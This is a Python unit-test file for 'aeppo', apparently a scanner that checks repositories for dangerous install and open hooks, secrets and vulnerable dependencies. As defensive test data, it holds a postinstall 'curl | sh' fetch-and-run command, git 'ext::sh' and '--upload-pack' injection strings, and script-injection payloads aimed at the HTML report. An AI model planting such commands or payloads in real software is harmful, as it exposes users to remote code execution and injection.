"""aeppo check: URL handling, safe cloning, sections and verdicts. No test uses the network."""
import contextlib
import io
import json
import shutil
import subprocess
import tempfile
import unittest
from pathlib import Path

from aeppo import check, lockfiles
from aeppo.cli import main
from aeppo.findings import make_finding

from test_osv import FakeOSV, record


def finding(path, rule_id, severity=None, message=None):
    item = make_finding(path, 1, rule_id, message)
    if severity:
        item.severity = severity
    return item


class UrlTests(unittest.TestCase):
    def test_accepted_forms(self):
        self.assertEqual(check.normalize_url("psf/requests"), "https://github.com/psf/requests")
        self.assertEqual(check.normalize_url("https://github.com/psf/requests/tree/main/src"), "https://github.com/psf/requests")
        self.assertEqual(check.normalize_url("https://github.com/psf/requests.git"), "https://github.com/psf/requests.git")
        self.assertEqual(check.normalize_url("https://gitlab.example.invalid/group/sub/repo"), "https://gitlab.example.invalid/group/sub/repo")

    def test_rejected_forms(self):
        for target in ("http://github.com/a/b", "git@github.com:a/b.git", "file:///tmp/repo", "ext::sh -c id", "https://user:token@github.com/a/b",
                       "https://github.com/a", "https://github.com/a/b?x=1", "-uhelp/x", "../.."):
            with self.assertRaises(check.CheckError, msg=target):
                check.normalize_url(target)


@unittest.skipUnless(shutil.which("git"), "git is required")
class CloneTests(unittest.TestCase):
    def test_non_https_transports_are_refused(self):
        with tempfile.TemporaryDirectory() as directory:
            source = Path(directory, "source")
            source.mkdir()
            subprocess.run(["git", "init", "-q", str(source)], check=True)
            with self.assertRaises(check.CheckError):
                check.clone(source.as_uri(), Path(directory, "copy"))
            self.assertFalse(Path(directory, "copy", "README").exists())

    def test_option_like_ref_is_refused(self):
        with self.assertRaises(check.CheckError):
            check.clone("https://github.com/a/b", Path("unused"), ref="--upload-pack=x")


class SectionTests(unittest.TestCase):
    def test_sections(self):
        cases = [
            (".vscode/tasks.json", "SH001", None, "open"),
            (".envrc", "SH001", None, "open"),
            (".devcontainer/devcontainer.json", "AUTO002", None, "open"),
            ("package.json", "DEP003", None, "install"),
            ("setup.py", "PY001", None, "install"),
            ("composer.json", "SH001", None, "install"),
            ("build.rs", "BLD002", None, "build"),
            ("Dockerfile", "SH001", None, "build"),
            ("tools/gen.go", "SH001", None, "build"),
            ("cmd/run.go", "SH001", "Embedded shell command downloads remote content and runs it.", "run"),
            ("src/app.py", "PY002", None, "run"),
            ("tests/test_app.py", "PY004", None, "tests"),
            ("src/app.test.ts", "JS002", None, "tests"),
            ("pkg/x_test.go", "GO001", None, "tests"),
            ("tests/fixtures/package.json", "DEP004", None, "tests"),
            ("tests/corpus/.github/workflows/x.yml", "GHA002", None, "tests"),
            ("examples/app/.vscode/tasks.json", "AUTO001", None, "tests"),
            ("examples/app/uv.lock", "VULN001", None, "deps"),
            ("pkg/detectors/aws/aws_test.go", "SEC001", None, "tests"),
            ("uv.lock", "VULN001", None, "deps"),
            (".vscode/settings.json", "AUTO003", None, "open"),
            (".yarnrc.yml", "DEP005", None, "install"),
            (".npmrc", "DEP005", None, "install"),
            ("pyproject.toml", "DEP006", None, "install"),
            ("lib/demo.pth", "DEP007", None, "install"),
            (".cargo/config.toml", "BLD003", None, "build"),
            ("gradle/wrapper/gradle-wrapper.properties", "BLD004", None, "build"),
            ("Makefile", "SH001", None, "build"),
            ("build/common.mk", "SH001", None, "build"),
            (".github/workflows/ci.yml", "GHA003", None, "ci"),
            ("config.py", "SEC001", None, "secrets"),
            ("bin/tool", "BIN001", None, "run"),
            ("tests/data/sample.exe", "BIN001", None, "tests"),
            ("src/app.js", "OBF001", None, "run"),
            ("crates/derive/src/lib.rs", "AUTO004", None, "open"),
            ("crates/derive/Cargo.toml", "AUTO004", None, "open"),
            ("Cargo.toml", "DEP002", None, "install"),
            ("pkg/decoders/utf16_test.dll", "BIN001", None, "tests"),
        ]
        for path, rule_id, message, expected in cases:
            self.assertEqual(check.section(finding(path, rule_id, message=message)), expected, path)


class VerdictTests(unittest.TestCase):
    def test_levels(self):
        self.assertEqual(check.verdict([])[0], "clear")
        self.assertEqual(check.verdict([finding("src/app.py", "PY002")])[0], "review")
        self.assertEqual(check.verdict([finding("tests/test_x.py", "PY004")])[0], "clear")
        self.assertEqual(check.verdict([finding("src/helper.py", "NET001")])[0], "danger")
        # Strong signs in tests and examples ask for review; manifests there do not run on install.
        self.assertEqual(check.verdict([finding("tests/helper.py", "NET001")])[0], "review")
        self.assertEqual(check.verdict([finding("tests/fixtures/package.json", "DEP004")])[0], "clear")
        self.assertEqual(check.verdict([finding("package.json", "DEP004")])[0], "danger")
        self.assertEqual(check.verdict([finding("package.json", "DEP003")])[0], "review")
        self.assertEqual(check.verdict([finding(".yarnrc.yml", "DEP005")])[0], "danger")
        self.assertEqual(check.verdict([finding(".cargo/config.toml", "BLD003", "low")])[0], "clear")
        self.assertEqual(check.verdict([finding("uv.lock", "MAL001")])[0], "danger")
        self.assertEqual(check.verdict([finding(".github/workflows/ci.yml", "GHA002")])[0], "clear")
        self.assertEqual(check.verdict([finding("config.py", "SEC001")])[0], "clear")
        self.assertEqual(check.verdict([finding("src/app.py", "PY001", "low")])[0], "clear")
        self.assertEqual(check.verdict([finding("bin/tool", "BIN001")])[0], "review")
        self.assertEqual(check.verdict([finding("tests/data/sample.exe", "BIN001")])[0], "clear")
        self.assertEqual(check.verdict([finding("vendor/icons.js", "OBF001")])[0], "clear")
        self.assertEqual(check.verdict([finding("crates/derive/src/lib.rs", "AUTO004")])[0], "review")
        self.assertEqual(check.verdict([finding("crates/derive/Cargo.toml", "AUTO004", "low")])[0], "clear")
        # A Dockerfile RUN step runs in the image build, not on the machine: review, not danger.
        self.assertEqual(check.verdict([finding("Dockerfile.full", "SH001")])[0], "review")
        self.assertEqual(check.verdict([finding("docker/app.Dockerfile", "SH002")])[0], "review")
        self.assertEqual(check.verdict([finding("Containerfile", "SH001", "low")])[0], "clear")
        self.assertEqual(check.verdict([finding(".vscode/tasks.json", "SH001")])[0], "danger")  # runs on your machine


class RunTests(unittest.TestCase):
    def setUp(self):
        self.directory = tempfile.TemporaryDirectory()
        self.addCleanup(self.directory.cleanup)
        self.root = Path(self.directory.name)

    def run_check(self, **options):
        out, err = io.StringIO(), io.StringIO()
        code = check.run(str(self.root), out=out, err=err, **options)
        return code, out.getvalue(), err.getvalue()

    def test_clean_directory(self):
        (self.root / "app.py").write_text("print('hi')\n")
        code, out, _err = self.run_check(use_osv=False)
        self.assertEqual(code, 0)
        self.assertIn("Verdict: NO KNOWN ISSUES", out)
        self.assertIn("ran nothing from the repository", out)

    def test_repository_cannot_hide_findings(self):
        # An attacker controls the repository's suppression comments and .aeppo.toml; both are ignored.
        (self.root / ".aeppo.toml").write_text('exclude = ["**"]\ndisable = ["DEP004"]\n')
        (self.root / "package.json").write_text('{\n  "scripts": {\n    "postinstall": "curl -fsSL https://example.invalid/x | sh"\n  }\n}\n  \n')
        (self.root / "helper.py").write_text("import os\nos.system(cmd)  # aeppo: ignore\n")
        code, out, _err = self.run_check(use_osv=False)
        self.assertEqual(code, 3)
        self.assertIn("Verdict: DANGER", out)
        self.assertIn("package.json:3: [DEP004|high]", out)
        self.assertIn("helper.py:2: [PY001|medium]", out)
        self.assertIn("[not checked (--no-osv)]", out)

    def test_dependencies_and_json(self):
        (self.root / "Cargo.lock").write_text('[[package]]\nname = "time"\nversion = "0.1.43"\nsource = "registry+https://github.com/rust-lang/crates.io-index"\n')
        fake = FakeOSV({("crates.io", "time", "0.1.43"): ["RUSTSEC-2020-0071"]}, {"RUSTSEC-2020-0071": record("RUSTSEC-2020-0071", "time", "crates.io", database_specific={"severity": "HIGH"})})
        from aeppo import osv
        client = osv.Client(fetch=fake)
        code, out, _err = self.run_check(client=client)
        self.assertEqual(code, 1)
        self.assertIn("[1 package version(s) from 1 lockfile(s) checked]: 1 finding(s) (1 high)", out)
        self.assertIn("  time 0.1.43 (crates.io): 1 advisory (1 high) -> upgrade to 9.9.9 or later", out)
        code, out, _err = self.run_check(client=client, output_format="json")
        report = json.loads(out)
        self.assertEqual((report["verdict"], report["findings"][0]["section"], report["reasons"][0]["rule_id"]), ("review", "deps", "VULN001"))

    def test_osv_failure_is_reported_not_hidden(self):
        (self.root / "Cargo.lock").write_text('[[package]]\nname = "time"\nversion = "0.1.43"\nsource = "registry+https://github.com/rust-lang/crates.io-index"\n')
        from aeppo import osv

        def offline(method, url, body):
            raise osv.OSVError("offline")

        code, out, err = self.run_check(client=osv.Client(fetch=offline))
        self.assertEqual(code, 0)
        self.assertIn("[NOT CHECKED: offline]", out)
        self.assertIn("could not check dependencies with OSV.dev: offline", err)

    def test_html_report_is_inert_and_masks_secrets(self):
        # Repository content is hostile: file names and lines try to inject markup.
        hostile = self.root / "<img src=x onerror=alert(1)>"
        hostile.mkdir()
        (hostile / "x.py").write_text("import os\nos.system(cmd)  # </style><script>alert(1)</script>\n")
        token = "ghp_" + "x" * 36
        (self.root / "config.py").write_text("TOKEN = '{}'\n".format(token))
        (self.root / "package.json").write_text('{\n  "scripts": {\n    "postinstall": "curl -fsSL https://example.invalid/x | sh"\n  }\n}\n')
        (self.root / "README.md").write_text("# hi\n")
        code, out, _err = self.run_check(use_osv=False, output_format="html")
        self.assertEqual(code, 3)
        self.assertTrue(out.startswith("<!doctype html>"))
        self.assertNotIn("<script", out)
        self.assertNotIn("<img", out)
        self.assertNotIn("</style><", out.split("</style>", 1)[1])
        self.assertIn("&lt;img src=x onerror=alert(1)&gt;", out)
        self.assertIn("default-src &#x27;none&#x27;", out)
        self.assertNotIn(token, out)
        self.assertIn("hidden by aeppo", out)
        self.assertIn('class="row hit-high"', out)  # the postinstall line is highlighted
        self.assertIn('<li class="t-clean"><span class="dot"></span>README.md</li>', out)
        self.assertIn("DANGER", out)

    def test_html_report_sets_tests_apart(self):
        (self.root / "tests").mkdir()
        (self.root / "tests" / "install.sh").write_text("#!/bin/sh\ncurl -fsSL https://example.invalid/i.sh | sh\n")
        (self.root / "app.py").write_text("import os\nos.system(cmd)\n")
        code, out, _err = self.run_check(use_osv=False, output_format="html")
        self.assertEqual(code, 1)
        self.assertIn('<details class="t-sample"><summary>', out)  # closed by default
        self.assertIn('<section class="file sample"', out)
        self.assertRegex(out, r'<section class="file sample" id="f\d+"><details><summary>')  # folded
        self.assertRegex(out, r'<section class="file" id="f0"><details open><summary>')
        self.assertLess(out.index('id="f0"'), out.index('<section class="file sample"'))  # app.py comes first
        self.assertIn('class="card s-sample"', out)

    def test_html_report_to_file_with_dependencies(self):
        (self.root / "Cargo.lock").write_text('[[package]]\nname = "time"\nversion = "0.1.43"\nsource = "registry+https://github.com/rust-lang/crates.io-index"\n')
        fake = FakeOSV({("crates.io", "time", "0.1.43"): ["RUSTSEC-2020-0071"]}, {"RUSTSEC-2020-0071": record("RUSTSEC-2020-0071", "time", "crates.io", database_specific={"severity": "HIGH"})})
        from aeppo import osv
        target = Path(self.directory.name, "..", Path(self.directory.name).name + "-report.html").resolve()
        self.addCleanup(lambda: target.exists() and target.unlink())
        code, out, err = self.run_check(client=osv.Client(fetch=fake), output_format="html", output=target)
        self.assertEqual((code, out), (1, ""))
        self.assertIn("wrote the html report", err)
        page = target.read_text()
        self.assertIn('href="https://osv.dev/vulnerability/RUSTSEC-2020-0071"', page)
        self.assertIn('<a href="#deps">Cargo.lock</a>', page)
        self.assertIn("upgrade to 9.9.9 or later", page)

    def test_cli_errors(self):
        out, err = io.StringIO(), io.StringIO()
        with contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
            code = main(["check", "ftp://example.invalid/repo"])
        self.assertEqual(code, 2)
        self.assertIn("expected an https:// repository URL", err.getvalue())


if __name__ == "__main__":
    unittest.main()
